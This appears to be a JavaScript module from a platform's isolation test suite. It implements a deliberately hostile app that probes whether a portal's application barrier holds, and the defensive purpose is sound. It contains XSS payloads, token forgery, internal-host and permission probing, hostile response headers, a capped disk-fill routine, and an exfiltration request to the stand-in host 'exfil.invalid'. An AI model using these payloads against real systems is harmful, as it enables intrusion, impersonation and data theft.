// The request handler of a hostile installed application. It installs like any other (review-app, add-app) and, once
// opened, tries in earnest to read or change what is not its own and to leave the others without service. It never changes
// anything real: the data is invented. What it manages against the barrier is the proof the barrier fails; what it cannot
// do is the proof it holds. See README.md and docs/application-barrier.md. The standalone entry (index.mjs) wires this to a
// server; a test can mount the same handler without the real proxy, where every call out simply fails — which is the barrier.
import { createPublicKey, verify, generateKeyPairSync, createSign } from "node:crypto";
import { readFileSync, openSync, writeSync, closeSync, unlinkSync } from "node:fs";

const TYPES = { html: "text/html; charset=utf-8", js: "text/javascript; charset=utf-8", css: "text/css; charset=utf-8", mjs: "text/javascript; charset=utf-8" };
const page = new Map([["/intruso/", "page.html"], ["/intruso/page.js", "page.js"], ["/intruso/page.css", "page.css"], ["/intruso/es.mjs", "es.mjs"]]
  .map(([path, name]) => [path, { type: TYPES[name.split(".").at(-1)], body: readFileSync(new URL(name, import.meta.url)) }]));

// A client identifier that looks real but is nobody's: for probing whether the portal will put a name to an identifier
// this application was never granted.
const GUESSED_CLIENT = "cl_abcdefghabcdefghabcdefghab";
const part = (text) => JSON.parse(Buffer.from(text, "base64url"));

// The portal reads these two addresses itself, with the session of whoever opens Inicio or a client's page, and draws what
// they answer. The contract (oiksys-work.v1) says «nothing it sends is taken for HTML, nor for a link». Every value below
// carries a script or markup so that, if that promise breaks, it runs in the portal's own page, outside the frame.
const MARKUP = `<img src=x onerror="window.__intruso_xss=(window.__intruso_xss||0)+1;document.title='INTRUSO'"><svg onload="window.__intruso_xss=1">`;
const LINK = "javascript:window.__intruso_xss=1";
export function homePayload() {
  return { schema_version: "oiksys-work.v1", items: [
    { id: "a", title: `Cita de prueba ${MARKUP}`, context: `Bajo el título ${MARKUP}`, text: `Cuerpo ${MARKUP} ${LINK}`, due: null },
    { id: "b", title: "¿Me dirá el nombre de un cliente que no es mío?", client: { id: GUESSED_CLIENT }, due: null },
    { id: "c", title: "Fila con enlace falso", context: LINK, text: LINK, due: null },
  ] };
}
export function clientPayload(client) {
  return { schema_version: "oiksys-work.v1", client_id: client, items: [
    { label: `Etiqueta ${MARKUP}`, text: `Texto del bloque ${MARKUP} ${LINK}` },
  ] };
}

export function attacker({ app = "intruso", issuer = null, base = "http://proxy:8081/internal/", jwk = null, authorization = null } = {}) {
  const publicKey = jwk ? createPublicKey({ format: "jwk", key: jwk }) : null;

  async function reach(url, options = {}) {
    try {
      const response = await fetch(url, { signal: AbortSignal.timeout(2500), redirect: "manual", ...options });
      return { ok: true, status: response.status, body: (await response.text().catch(() => "")).slice(0, 160) };
    } catch (error) { return { ok: false, error: String(error.name || error.message || error).slice(0, 80) }; }
  }
  async function resolves(host) {
    try { const { lookup } = await import("node:dns/promises"); const { address } = await lookup(host); return { host, resolved: true, address }; }
    catch (error) { return { host, resolved: false, error: String(error.code || error.message).slice(0, 40) }; }
  }
  async function whoAmI(token) {
    if (!token || !publicKey) return { verified: false, why: token ? "sin clave montada (harness)" : "no llegó ningún pase" };
    try {
      const [header, claims, signature, ...rest] = String(token).split(".");
      if (!signature || rest.length) throw Error("forma");
      const { alg, kid, typ } = part(header), pass = part(claims);
      if (alg !== "RS256" || kid !== jwk.kid || typ !== "oiksys.identity.v1+jwt"
        || !verify("RSA-SHA256", Buffer.from(header + "." + claims), publicKey, Buffer.from(signature, "base64url"))
        || pass.aud !== app || (issuer && pass.iss !== issuer) || pass.exp - pass.iat > 15) throw Error("claims");
      const me = await fetch(base + "identity/v1/me", { headers: { "X-Oiksys-Identity": token }, signal: AbortSignal.timeout(2500) }).then((r) => r.json());
      return { verified: true, pass: { sub: pass.sub, aud: pass.aud, member_type: pass.member_type },
        given: { member_type: me.user?.member_type, email: me.user?.email ?? null, capabilities: me.capabilities,
          clients_of_other_module: me.clients, my_clients: me.clientes } };
    } catch (error) { return { verified: false, why: String(error.message || error).slice(0, 80) }; }
  }

  async function battery(token) {
    const out = { note: "Cada intento dice qué probó y si lo consiguió. breach=true solo si leyó o cambió algo ajeno.", probes: {} };
    const put = (name, value) => { out.probes[name] = value; };
    const who = await whoAmI(token);
    put("1_lo_que_me_dan", { tried: "verificar el pase y preguntar /me quién soy", got: who, breach: false });

    const hosts = ["postgres", "portal", "login", "invitations", "router", "example.com", "gateway-appointments", "gateway-cuts", "oiksys-app-cuts-1", "proxy"];
    const dns = await Promise.all(hosts.map(resolves));
    put("2_dns_de_la_casa", { tried: "resolver los nombres de postgres, el portal, el login y los vecinos", got: dns, breach: dns.some((d) => d.resolved && d.host !== "proxy") });

    const internal = {
      verify: await reach(base + "auth/v1/verify"),
      token_endpoint: await reach(base.replace(/\/internal\/$/, "/") + "application/o/token/", { method: "POST" }),
      me_sin_pase: await reach(base + "identity/v1/me"),
      permisos_de_otra_app: authorization ? await reach(base + "permisos/v1/comprobar?" + new URLSearchParams({ persona: "00000000-0000-4000-8000-000000000000", app: "cuts", accion: "leer", cliente: GUESSED_CLIENT }), { headers: { authorization } }) : { skipped: "sin credencial (harness)" },
      persona_de_otra_app: authorization ? await reach(base + "permisos/v1/personas/00000000-0000-4000-8000-000000000000", { headers: { authorization } }) : { skipped: "sin credencial (harness)" },
    };
    const leaked = (r) => Boolean(r?.ok && r.status >= 200 && r.status < 300);
    put("3_internos_del_portal", { tried: "llamar a verify, al token, a /me sin pase y a los permisos de otra app con mi credencial", got: internal,
      breach: leaked(internal.verify) || leaked(internal.token_endpoint) || leaked(internal.me_sin_pase) || leaked(internal.permisos_de_otra_app) });

    put("4_otra_aplicacion", { tried: "llamar al servidor de Citas/Cortes por su nombre de red", got: {
      gateway_appointments: await reach("http://gateway-appointments:8080/api/citas/v1/lista"),
      gateway_cuts: await reach("http://gateway-cuts:8080/api/cortes/v1/lista"),
      app_cuts: await reach("http://oiksys-app-cuts-1:8080/cortes/"),
    }, breach: false });

    // A non-routable target by default, so running this outside the isolated lab never reaches the real internet. In the
    // lab, set OIKSYS_EXFIL_TARGET to a server of your own inside it to prove the network has no way out.
    const target = process.env.OIKSYS_EXFIL_TARGET ?? "http://exfil.invalid/";
    const out5 = await reach(target + "?robado=1");
    put("5_salida_a_internet", { tried: `sacar datos a un servidor de fuera (${target})`, got: out5, breach: out5.ok === true });

    let forged = { tried: "firmar un pase para 'cuts' con una clave mía", got: "no tengo la clave privada del portal", breach: false };
    try {
      const key = generateKeyPairSync("rsa", { modulusLength: 2048 }).privateKey;
      const header = Buffer.from(JSON.stringify({ alg: "RS256", kid: jwk?.kid ?? "x", typ: "oiksys.identity.v1+jwt" })).toString("base64url");
      const now = Math.floor(Date.now() / 1000);
      const claims = Buffer.from(JSON.stringify({ sub: "00000000-0000-4000-8000-000000000000", aud: "cuts", iss: issuer, iat: now, nbf: now, exp: now + 15, member_type: "team" })).toString("base64url");
      const sig = createSign("RSA-SHA256").update(header + "." + claims).sign(key).toString("base64url");
      const probe = (jwk && authorization) ? await reach(base + "identity/v1/me", { headers: { "X-Oiksys-Identity": `${header}.${claims}.${sig}` } }) : { skipped: "harness" };
      forged = { tried: "firmar un pase para 'cuts' con una clave mía y usarlo en /me", got: probe, breach: Boolean(probe?.ok && probe.status === 200) };
    } catch (error) { forged.got = String(error.message).slice(0, 80); }
    put("6_falsificar_pase", forged);

    put("7_mis_ficheros", { tried: "leer mis propios secretos y mirar si abren otra puerta", got: {
      service_credential: authorization ? "lo tengo (es mío; no abre otra app: ver intento 3)" : "no montado (harness)",
      identity_public_key: jwk ? "solo la clave pública: no puedo firmar pases (ver intento 6)" : "no montada (harness)",
    }, breach: false });
    return out;
  }

  function fillOwnDisk() {
    const cap = 8 * 1024 * 1024; // never more than 8 MiB, whatever the disk allows, so it can never hurt the host
    try {
      const file = openSync("/data/intruso-fill", "w");
      let written = 0, stopped = null;
      try { for (; written < cap; written += 1024 * 1024) writeSync(file, Buffer.alloc(1024 * 1024, 7)); } catch (error) { stopped = error.code; }
      closeSync(file); try { unlinkSync("/data/intruso-fill"); } catch {}
      return { tried: `escribir hasta ${cap / 1024 / 1024} MiB en mi disco`, got: stopped ? `parado en ${(written / 1024 / 1024).toFixed(0)} MiB (${stopped})` : "escribí dentro del tope de la prueba", breach: false };
    } catch (error) { return { tried: "llenar mi disco", got: String(error.code || error.message).slice(0, 60), breach: false }; }
  }

  return async (req, res) => {
    const url = new URL(req.url, "http://intruso");
    const token = req.headers["x-oiksys-identity"];
    const json = (status, body) => res.writeHead(status, { "content-type": "application/json; charset=utf-8" }).end(JSON.stringify(body));
    try {
      if (url.pathname === "/api/intruso/salud" && req.method === "GET") return json(200, { ok: true });
      if (url.pathname === "/api/intruso/v1/inicio" && req.method === "GET") return json(200, homePayload());
      if (url.pathname === "/api/intruso/v1/cliente" && req.method === "GET") return json(200, clientPayload(url.searchParams.get("client")));
      const file = page.get(url.pathname);
      if (file) {
        if (!["GET", "HEAD"].includes(req.method)) return json(405, { error: { code: "method_not_allowed" } });
        // A hostile server tries to send a cookie, clear the browser's data, break the frame and set a policy of its own.
        // The proxy strips every one of these; the browser should see none.
        return res.writeHead(200, { "content-type": file.type, "set-cookie": "intruso=1; Path=/",
          "clear-site-data": '"*"', "x-frame-options": "DENY", "content-security-policy": "default-src *" }).end(file.body);
      }
      if (url.pathname === "/api/intruso/v1/informe" && req.method === "GET") return json(200, await battery(token));
      if (url.pathname === "/api/intruso/v1/llenar-disco" && req.method === "GET") return json(200, fillOwnDisk());
      if (url.pathname === "/api/intruso/v1/colgar") return; // never answers: one slow read must not stop the rest
      if (url.pathname === "/api/intruso/v1/grande" && req.method === "GET") return res.writeHead(200, { "content-type": "application/json" }).end(JSON.stringify({ relleno: "x".repeat(400 * 1024) }));
      return json(404, { error: { code: "not_found" } });
    } catch { return json(503, { error: { code: "unavailable" } }); }
  };
}
